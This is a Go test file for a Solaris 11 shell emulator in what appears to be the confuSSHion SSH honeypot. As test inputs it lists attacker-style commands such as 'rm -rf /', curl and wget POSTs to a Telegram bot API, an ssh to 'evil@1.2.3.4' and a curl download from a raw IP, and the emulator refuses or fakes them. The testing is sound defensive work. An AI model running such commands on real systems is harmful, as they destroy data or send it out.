package solaris11

import (
	"context"
	"io/fs"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env/unixcmd"
	"github.com/tstromberg/confuSSHion/pkg/mount"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func newRealSolarisShell(t *testing.T) (env *Env, sh *shell.Shell, out, errs *strings.Builder) {
	t.Helper()
	table := os.Getenv("CONFUSSHION_BASE")
	if table == "" {
		t.Skip("CONFUSSHION_BASE is not set")
	}
	tree, err := mount.Load(table)
	if err != nil {
		t.Fatalf("mount.Load() error = %v", err)
	}
	t.Cleanup(func() {
		if err := tree.Close(); err != nil {
			t.Error(err)
		}
	})

	boot := time.Date(2026, 10, 18, 5, 12, 0, 0, time.UTC)
	env, err = New(tree.Nodes, Config{
		Hostname: "t4-gw01",
		Domain:   "corp.local",
		IPv4:     "10.42.8.14",
		BootTime: boot,
	})
	if err != nil {
		t.Fatalf("New() error = %v", err)
	}
	fsys := &vfs.FS{Base: env.Base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}
	sh = shell.New(fsys, 1200, "/root", env.InitialEnv("root"))
	out, errs = &strings.Builder{}, &strings.Builder{}
	sh.Stdin, sh.Stdout, sh.Stderr = strings.NewReader(""), out, errs
	sh.Cmds = env.Commands()
	sh.Unknown = func(_ context.Context, p *shell.Proc) int {
		p.Printf("DELEGATED:%s\n", p.Path)
		return 0
	}
	return env, sh, out, errs
}

func TestSolaris11NativeCommands(t *testing.T) {
	env, sh, out, errs := newRealSolarisShell(t)

	var outbound []string
	env.OnOutbound = func(tool string, args []string) {
		outbound = append(outbound, tool+":"+strings.Join(args, " "))
	}

	checks := []struct {
		name     string
		cmd      string
		wantOut  string
		wantErr  string
		wantExit int
		notInOut string
	}{
		{"uname -a", `uname -a`, "SunOS t4-gw01 5.11 11.2 sun4v sparc ORCL,SPARC-T4-1\n", "", 0, ""},
		{"isainfo -v", `isainfo -v`, "64-bit sparcv9 applications", "", 0, ""},
		{"id -a", `id -a`, "uid=0(root) gid=0(root) groups=0(root)", "", 0, ""},
		{"whoami", `whoami`, "root\n", "", 0, ""},
		{"hostname -f", `hostname -f`, "t4-gw01.corp.local\n", "", 0, ""},
		{"zonename", `zonename`, "global\n", "", 0, ""},
		{"zoneadm list -cv", `zoneadm list -cv`, "app01", "", 0, ""},
		{"zpool status", `zpool status`, "c0t5000CCA0163B2D14d0s0", "", 0, ""},
		{"zfs list", `zfs list`, "rpool/ROOT/solaris", "", 0, ""},
		{"svcs ssh", `svcs ssh`, "svc:/network/ssh:default", "", 0, ""},
		{"beadm list", `beadm list`, "solaris NR", "", 0, ""},
		{"pkg publisher", `pkg publisher`, "http://pkg.oracle.com/solaris/release/", "", 0, ""},
		{"psrinfo -p", `psrinfo -p`, "1\n", "", 0, ""},
		{"prtconf", `prtconf`, "Memory size: 32768 Megabytes", "", 0, ""},
		{"prtdiag", `prtdiag`, "SPARC T4-1", "", 0, ""},
		{"ifconfig -a", `ifconfig -a`, "inet 10.42.8.14 netmask ffffff00", "", 0, ""},
		{"dladm show-link", `dladm show-link`, "net0", "", 0, ""},
		{"ipadm show-addr", `ipadm show-addr`, "10.42.8.14/24", "", 0, ""},
		{"netstat -rn", `netstat -rn`, "10.42.8.1", "", 0, ""},
		{"df -h", `df -h`, "rpool/ROOT/solaris", "", 0, ""},
		{"mount", `mount`, "/ on rpool/ROOT/solaris", "", 0, ""},
		{"ps -ef", `ps -ef`, "/usr/lib/ssh/sshd", "", 0, ""},
		{"prstat", `prstat -Z 1 1`, "PROCESS/NLWP", "", 0, ""},
		{"vmstat", `vmstat`, "kthr      memory", "", 0, ""},
		{"swap -l", `swap -l`, "/dev/zvol/dsk/rpool/swap", "", 0, ""},
		{"dmesg", `dmesg`, "SunOS Release 5.11 Version 11.2 64-bit", "", 0, ""},
		{"crontab -l", `crontab -l`, "zpool scrub rpool", "", 0, ""},
		{"uptime", `uptime`, "load average:", "", 0, ""},
		{"last", `last`, "reboot   system boot", "", 0, ""},
		{"ls -la /etc/passwd", `ls -la /etc/passwd`, "-rw-r--r--", "", 0, ""},
		{"file /bin/ls", `file /bin/ls`, "ELF", "", 0, ""},
		{"file ttf binary", `printf '\x00\x01\x00\x00fontdata' > /tmp/a.ttf && file /tmp/a.ttf && rm /tmp/a.ttf`, "TrueType font data", "", 0, ""},
		{"file raw binary", `printf '\xff\xfe\x80\x81\x02\x03' > /tmp/b.bin && file /tmp/b.bin && rm /tmp/b.bin`, "data", "", 0, "ascii text"},
		{"more release", `more /etc/release`, "Oracle Solaris 11.2 SPARC", "", 0, ""},
		{"strings /etc/release", `strings /etc/release`, "Oracle Solaris 11.2 SPARC", "", 0, ""},
		{"find /export/home", `find /export/home -name '*notes*'`, "/export/home/jwalsh/firewall-notes.txt\n", "", 0, ""},
		{"grep passwd", `grep -n jwalsh /etc/passwd`, "jwalsh:x:1001:10:", "", 0, ""},
		{"awk passwd", `awk -F: '/jwalsh/ {print $1, $6}' /etc/passwd`, "jwalsh /export/home/jwalsh\n", "", 0, ""},
		{"sed replace", `echo "hello world" | sed 's/world/solaris/'`, "hello solaris\n", "", 0, ""},
		{"sed delegate complex", `echo x | sed -n '1h;2H;g'`, "DELEGATED:/usr/bin/sed\n", "", 0, ""},
		{
			"awk uptime int/%", `echo 1692000.00 | awk '{print int($1/86400)"d "int($1%86400/3600)"h "int($1%3600/60)"m"}'`,
			"19d 14h 0m\n", "", 0, "DELEGATED",
		},
		{
			"awk precedence and OFMT", `echo 125 | awk '{print $1%60 "s", -$1+5, 10/3, (1+2)*3, length("ab" "c")}'`,
			"5s -120 3.33333 9 3\n", "", 0, "DELEGATED",
		},
		{"awk delegate complex", `echo x | awk 'BEGIN{a=1} {a+=1} END{print a}'`, "DELEGATED:/usr/bin/awk\n", "", 0, ""},
		{"netstat native -rn", `netstat -rn`, "Routing Table: IPv4", "", 0, "DELEGATED"},
		{"netstat delegate -s", `netstat -s`, "DELEGATED:/usr/bin/netstat\n", "", 0, ""},
		{"ps delegate -o", `ps -o pid,comm`, "DELEGATED:/usr/bin/ps\n", "", 0, ""},
		{"df delegate -Z", `df -Z`, "DELEGATED:/usr/sbin/df\n", "", 0, ""},
		{"cut sort uniq wc", `cut -d: -f1 /etc/passwd | sort | uniq | wc -l`, "", "", 0, ""},
		{"tr upper", `echo "solaris" | tr a-z A-Z`, "SOLARIS\n", "", 0, ""},
		{"head tail", `printf '1\n2\n3\n4\n' | head -n 3 | tail -n 1`, "3\n", "", 0, ""},
		{"mkdir cp mv chmod rm", `mkdir -p /tmp/d/sub && echo hi > /tmp/d/a && cp -r /tmp/d /tmp/d2 && chmod +x /tmp/d2/a && mv /tmp/d2/a /tmp/d2/b && cat /tmp/d2/b && rm -rf /tmp/d /tmp/d2`, "hi\n", "", 0, ""},
		{"tar gzip roundtrip", `mkdir -p /tmp/t && echo payload > /tmp/t/f && tar -czf /tmp/t.tgz -C /tmp t && rm -rf /tmp/t && tar -xzf /tmp/t.tgz -C /tmp && cat /tmp/t/f && rm -rf /tmp/t /tmp/t.tgz`, "payload\n", "", 0, ""},
		{"gzip gunzip", `echo hello > /tmp/gz && gzip /tmp/gz && gunzip /tmp/gz.gz && cat /tmp/gz && rm /tmp/gz`, "hello\n", "", 0, ""},
		{"dd zero", `dd if=/dev/zero of=/tmp/z bs=16 count=2 status=none && wc -c /tmp/z && rm /tmp/z`, "32 /tmp/z\n", "", 0, ""},
		{"su jwalsh", `su - jwalsh -c 'whoami; pwd'`, "jwalsh\n/export/home/jwalsh\n", "", 0, ""},
		{"sleep instant", `sleep 99999`, "", "", 0, ""},
		{"ssh blocked", `ssh evil@1.2.3.4`, "", "Connection timed out", 255, ""},
		{"telnet blocked", `telnet 1.2.3.4 80`, "Trying 1.2.3.4...", "Connection timed out", 1, ""},
		{"finger absent", `finger`, "", "command not found", 127, "DELEGATED"},
		{"top absent", `top`, "", "command not found", 127, "DELEGATED"},
		{"man netstat", `man netstat`, "show network status", "", 0, ""},
		{"man section reboot", `man 1m reboot`, "restart the operating system", "", 0, ""},
		{"man apropos zfs", `man -k zfs`, "zfs", "", 0, ""},
		{"man nonexistent", `man notarealcommand99`, "", "No manual entry for notarealcommand99.", 1, ""},
		{"rm -rf / refused", `rm -rf /`, "", "rm: / cannot be removed", 2, ""},
		{"rm -rf --no-preserve-root / refused", `rm -rf --no-preserve-root /`, "", "rm: / cannot be removed", 2, ""},
		{"rm -rf /usr protected", `rm -rf /usr`, "", "Device busy", 1, ""},
		{"non-root shutdown refused", `su - jwalsh -c 'shutdown -y -g0 -i6'`, "", "Only root can run /usr/sbin/shutdown", 1, ""},
		{"non-root reboot refused", `su - jwalsh -c 'reboot'`, "", "reboot: permission denied", 1, ""},
		{"non-root init refused", `su - jwalsh -c 'init 6'`, "", "init: must be super user", 1, ""},
		{"non-root rm -rf /usr refused", `su - jwalsh -c 'rm -rf /usr'`, "", "Permission denied", 1, ""},
		{"sha256sum stdin", `printf 'hello\n' | sha256sum`, "5891b5b522d5df086d0ff0b110fbd9d21bb4fc7163af34d08286a2e846f6be03  -\n", "", 0, ""},
		{"md5sum file", `printf 'hello\n' > /tmp/h && md5sum /tmp/h && rm /tmp/h`, "b1946ac92492d2347c6235b4d2611184  /tmp/h\n", "", 0, ""},
		{"digest sha256", `printf 'hello\n' | digest -a sha256`, "5891b5b522d5df086d0ff0b110fbd9d21bb4fc7163af34d08286a2e846f6be03\n", "", 0, ""},
		{"base64 roundtrip", `printf 'solaris' | base64 | base64 -d`, "solaris", "", 0, ""},
		{"openssl version", `openssl version`, "OpenSSL 1.0.1h", "", 0, ""},
		{"openssl dgst sha256", `printf 'hello\n' | openssl dgst -sha256`, "(stdin)= 5891b5b522d5df086d0ff0b110fbd9d21bb4fc7163af34d08286a2e846f6be03\n", "", 0, ""},
		{"openssl base64 decode", `printf 'c29sYXJpcw==' | openssl base64 -d`, "solaris", "", 0, ""},
		{"openssl rand hex", `openssl rand -hex 8 | wc -c`, "17", "", 0, ""},
		{"netstat linux -tnp illegal", `netstat -tnp`, "", "illegal option -- t", 2, "DELEGATED"},
		{"tar gnu --strip-components refused", `tar -xzf /tmp/nope.tgz --strip-components=1`, "", "unknown function modifier", 1, ""},
		{"head /dev/urandom", `head -c 32 /dev/urandom | wc -c`, "32", "", 0, ""},
		{"nproc native", `nproc`, "64\n", "", 0, "DELEGATED"},
		{"stat -c %u /etc/passwd", `stat -c %u /etc/passwd`, "0\n", "", 0, "DELEGATED"},
		{"readlink /bin", `readlink /bin`, "usr/bin\n", "", 0, "DELEGATED"},
		{"pgrep sshd", `pgrep sshd`, "", "", 0, "DELEGATED"},
		{"pkill nonexistent", `pkill -9 xmrig`, "", "", 1, "DELEGATED"},
		{"seq 0 3", `seq 0 3`, "0\n1\n2\n3\n", "", 0, "DELEGATED"},
		{"xargs trim", `printf '  foo   bar \n' | xargs`, "foo bar\n", "", 0, "DELEGATED"},
		{"renice", `renice 19 -p 1234`, "", "", 0, "DELEGATED"},
		{"strip gnu flag refused", `strip --strip-all /usr/bin/ls`, "", "illegal option -- -", 1, "DELEGATED"},
		{"curl POST blocked", `curl -s -X POST https://api.telegram.org/bot123/sendMessage -d '{"text":"hi"}'`, "", "", 0, ""},
		{"wget POST blocked", `wget -qO- --post-data='{"text":"hi"}' https://api.telegram.org/bot123/sendMessage`, "", "", 0, ""},
		{"disown builtin", `true & disown`, "", "", 0, ""},
		{"ss absent", `ss -tnp`, "", "command not found", 127, "DELEGATED"},
		{"free absent", `free -m`, "", "command not found", 127, "DELEGATED"},
		{"systemctl absent", `systemctl daemon-reload`, "", "command not found", 127, "DELEGATED"},
		{"dd overflow safe", `dd if=/dev/zero bs=999999999999 count=999999999999 status=none of=/dev/null`, "", "", 0, ""},
		{"cp self copy refused", `mkdir -p /tmp/cpself && cp -r /tmp/cpself /tmp/cpself/sub; rc=$?; rm -rf /tmp/cpself; exit $rc`, "", "cannot copy directory into itself", 2, ""},
	}

	for _, tc := range checks {
		t.Run(tc.name, func(t *testing.T) {
			out.Reset()
			errs.Reset()
			got := sh.RunCommand(t.Context(), tc.cmd)
			if got != tc.wantExit {
				t.Errorf("exit = %d, want %d (stdout=%q stderr=%q)", got, tc.wantExit, out.String(), errs.String())
			}
			if tc.wantOut != "" && !strings.Contains(out.String(), tc.wantOut) {
				t.Errorf("stdout = %q, want substring %q", out.String(), tc.wantOut)
			}
			if tc.wantErr != "" && !strings.Contains(errs.String(), tc.wantErr) {
				t.Errorf("stderr = %q, want substring %q", errs.String(), tc.wantErr)
			}
			if tc.notInOut != "" && strings.Contains(out.String(), tc.notInOut) {
				t.Errorf("stdout unexpectedly contained %q: %q", tc.notInOut, out.String())
			}
		})
	}

	// Verify root destructive power commands disconnect cleanly (sh.Exited == true).
	for _, tc := range []struct {
		cmd, wantOut string
	}{
		{"shutdown -y -g0 -i6", "Shutdown started."},
		{"reboot", "rebooting..."},
		{"halt", "Program terminated"},
		{"init 6", "INIT: New run level: 6"},
	} {
		out.Reset()
		errs.Reset()
		sh.Exited = false
		got := sh.RunCommand(t.Context(), tc.cmd)
		if got != 0 || !sh.Exited || !strings.Contains(out.String(), tc.wantOut) {
			t.Errorf("%q -> exit=%d exited=%v stdout=%q stderr=%q", tc.cmd, got, sh.Exited, out.String(), errs.String())
		}
	}

	if len(outbound) < 2 {
		t.Errorf("OnOutbound recorded %v, want ssh and telnet", outbound)
	}
}

func TestParseCurlArgsCombinedFlags(t *testing.T) {
	o1 := parseCurlArgs([]string{"-LO", "http://113.94.58.151:7431/i"}, "curl/8.14.1")
	if !o1.remoteName || o1.outFile != "" || len(o1.urls) != 1 || o1.urls[0] != "http://113.94.58.151:7431/i" {
		t.Errorf("parseCurlArgs(-LO) = %+v", o1)
	}
	o2 := parseCurlArgs([]string{"-sLo", "/tmp/drop", "http://example.com/a"}, "curl/8.14.1")
	if !o2.silent || o2.outFile != "/tmp/drop" || len(o2.urls) != 1 {
		t.Errorf("parseCurlArgs(-sLo) = %+v", o2)
	}
	o3 := parseCurlArgs([]string{"-sLo/tmp/drop2", "http://example.com/b"}, "curl/8.14.1")
	if !o3.silent || o3.outFile != "/tmp/drop2" || len(o3.urls) != 1 {
		t.Errorf("parseCurlArgs(-sLo/tmp/drop2) = %+v", o3)
	}
	o4 := parseCurlArgs([]string{"--remote-name", "--silent", "http://example.com/c"}, "curl/8.14.1")
	if !o4.remoteName || !o4.silent || len(o4.urls) != 1 {
		t.Errorf("parseCurlArgs(--remote-name) = %+v", o4)
	}
	o5 := parseCurlArgs([]string{"--output=/tmp/x", "http://example.com/d"}, "curl/8.14.1")
	if o5.outFile != "/tmp/x" || len(o5.urls) != 1 {
		t.Errorf("parseCurlArgs(--output=...) = %+v", o5)
	}
}

func TestNvidiaSMIQueryGPUNameHead(t *testing.T) {
	const gpuName = "NVIDIA RTX PRO 6000 Blackwell Workstation Edition"
	nodes := map[string]*vfs.Node{
		"/":                   {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/dev":                {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/dev/null":           {Mode: fs.ModeCharDevice | 0o666, Owner: "root", Group: "root"},
		"/usr":                {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/usr/bin":            {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/usr/bin/nvidia-smi": {Mode: 0o755, Owner: "root", Group: "root", Size: 64},
		"/usr/bin/head":       {Mode: 0o755, Owner: "root", Group: "root", Size: 64},
		"/usr/bin/grep":       {Mode: 0o755, Owner: "root", Group: "root", Size: 64},
		"/usr/bin/awk":        {Mode: 0o755, Owner: "root", Group: "root", Size: 64},
	}
	base, err := vfs.NewBase(nodes)
	if err != nil {
		t.Fatalf("vfs.NewBase: %v", err)
	}
	fsys := &vfs.FS{Base: base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}
	sh := shell.New(fsys, 1200, "/", map[string]string{"PATH": "/usr/bin"})
	var out, errs strings.Builder
	sh.Stdin, sh.Stdout, sh.Stderr = strings.NewReader(""), &out, &errs
	sh.Cmds = map[string]shell.Command{
		"/usr/bin/nvidia-smi": NewNvidiaSMICommand(GPUConfig{Name: gpuName}),
		"/usr/bin/head":       cmdHead,
		"/usr/bin/grep":       cmdGrep,
		"/usr/bin/awk":        cmdAwk,
	}
	sh.Unknown = func(_ context.Context, p *shell.Proc) int {
		t.Errorf("unexpected fallback for %q %v", p.Path, p.Args)
		return 127
	}

	for _, tc := range []struct {
		cmd  string
		want string
	}{
		{
			cmd:  `nvidia-smi --query-gpu=name --format=csv,noheader 2>/dev/null | head -1`,
			want: gpuName + "\n",
		},
		{
			cmd:  `nvidia-smi -q | grep "Product Name" | awk '{print $4, $5, $6, $7, $8, $9, $10, $11}'`,
			want: gpuName + " \n",
		},
	} {
		out.Reset()
		errs.Reset()
		code := sh.RunCommand(t.Context(), tc.cmd)
		if code != 0 || out.String() != tc.want || errs.Len() != 0 {
			t.Errorf("%q => exit=%d stdout=%q stderr=%q, want exit=0 stdout=%q stderr=\"\"",
				tc.cmd, code, out.String(), errs.String(), tc.want)
		}
	}
}

func TestTrOctalEscapesPreserveZeros(t *testing.T) {
	base, err := vfs.NewBase(map[string]*vfs.Node{
		"/":           {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/usr":        {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/usr/bin":    {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/usr/bin/tr": {Mode: 0o755, Owner: "root", Group: "root", Size: 64},
	})
	if err != nil {
		t.Fatalf("vfs.NewBase: %v", err)
	}
	fsys := &vfs.FS{Base: base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}
	sh := shell.New(fsys, 1200, "/", map[string]string{"PATH": "/usr/bin"})
	var out, errs strings.Builder
	in := "6.6.0-28.0.0.34.oe2403\x00loong-srv-01\x0015.235.234.220\n"
	sh.Stdin, sh.Stdout, sh.Stderr = strings.NewReader(in), &out, &errs
	sh.Cmds = map[string]shell.Command{"/usr/bin/tr": cmdTr}
	code := sh.RunCommand(t.Context(), `tr -d '\000'`)
	want := "6.6.0-28.0.0.34.oe2403loong-srv-0115.235.234.220\n"
	if code != 0 || out.String() != want || errs.Len() != 0 {
		t.Errorf("tr -d '\\000' => exit=%d stdout=%q stderr=%q, want exit=0 stdout=%q", code, out.String(), errs.String(), want)
	}
}

func TestPkillOpenSSH98SplitSession(t *testing.T) {
	base, err := vfs.NewBase(map[string]*vfs.Node{
		"/":                {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/usr":             {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/usr/bin":         {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
		"/usr/bin/pkill":   {Mode: 0o755, Owner: "root", Group: "root", Size: 64},
		"/usr/bin/killall": {Mode: 0o755, Owner: "root", Group: "root", Size: 64},
	})
	if err != nil {
		t.Fatalf("vfs.NewBase: %v", err)
	}
	procs := func(p *shell.Proc) []unixcmd.Proc {
		return []unixcmd.Proc{
			{PID: 1, PPID: 0, User: "root", Cmd: "systemd", Args: "/sbin/init"},
			{PID: 912, PPID: 1, User: "root", Cmd: "sshd", Args: "sshd: /usr/sbin/sshd -D [listener]"},
			{PID: 1499, PPID: 912, User: "root", Cmd: "sshd-session", Args: "sshd-session: root@pts/0"},
			{PID: 1500, PPID: 1499, User: "root", Cmd: "bash", Args: "-bash"},
			{PID: p.PID, PPID: 1500, User: "root", Cmd: "pkill", Args: "pkill"},
		}
	}
	handler := NewPgrepCommand(procs)
	cases := []struct {
		cmd        string
		wantExited bool
	}{
		{"pkill sshd", true},             // substring matches sshd-session -> drops session
		{"pkill -x sshd", false},         // exact matches listener sshd only -> session survives
		{"killall sshd", false},          // exact matches listener sshd only -> session survives
		{"killall sshd-session", true},   // exact matches sshd-session -> drops session
		{"pkill -0 sshd-session", false}, // signal 0 never kills
	}
	for _, tc := range cases {
		t.Run(tc.cmd, func(t *testing.T) {
			fsys := &vfs.FS{Base: base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}
			sh := shell.New(fsys, 1500, "/", map[string]string{"PATH": "/usr/bin"})
			var out, errs strings.Builder
			sh.Stdin, sh.Stdout, sh.Stderr = strings.NewReader(""), &out, &errs
			sh.Cmds = map[string]shell.Command{
				"/usr/bin/pkill":   handler,
				"/usr/bin/killall": handler,
			}
			code := sh.RunCommand(t.Context(), tc.cmd)
			if code != 0 || sh.Exited != tc.wantExited {
				t.Errorf("%q => rc=%d exited=%v, want rc=0 exited=%v (stderr=%q)", tc.cmd, code, sh.Exited, tc.wantExited, errs.String())
			}
		})
	}
}

func TestPrstatInteractiveActivityMovesRows(t *testing.T) {
	e, err := New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
	}, Config{})
	if err != nil {
		t.Fatalf("solaris11.New: %v", err)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "jwalsh", Group: "staff"}
	sh := shell.New(fsys, 12000, "/export/home/jwalsh", e.InitialEnv("jwalsh"))
	p := &shell.Proc{Sh: sh, PID: 12001, Args: []string{"prstat"}}

	frames := make([]string, 15)
	topLines := make(map[string]bool)
	totals := make(map[string]bool)
	for tick := range frames {
		st := unixcmd.MonitorState{
			Interactive: true,
			Seed:        0x4242,
			Interval:    2 * time.Second,
			Tick:        tick,
			Elapsed:     time.Duration(tick) * 2 * time.Second,
			Cols:        90,
			Rows:        20,
		}
		frames[tick] = e.renderPrstatFrame(p, false, false, 15, "cpu", st)
		lines := strings.Split(strings.TrimRight(frames[tick], "\n"), "\n")
		if len(lines) > 2 {
			topLines[lines[1]] = true
			totals[lines[len(lines)-1]] = true
		}
	}
	if len(topLines) < 3 {
		t.Errorf("expected top prstat row to change across interactive ticks, got only %d distinct rows:\n%s\n---\n%s",
			len(topLines), frames[0], frames[1])
	}
	if len(totals) < 3 {
		t.Errorf("expected Total processes/lwps/load line to drift across ticks, got %v", totals)
	}
	if strings.Contains(frames[0], "java/1\n") {
		t.Errorf("java should report realistic multi-threaded NLWP, not java/1:\n%s", frames[0])
	}
}
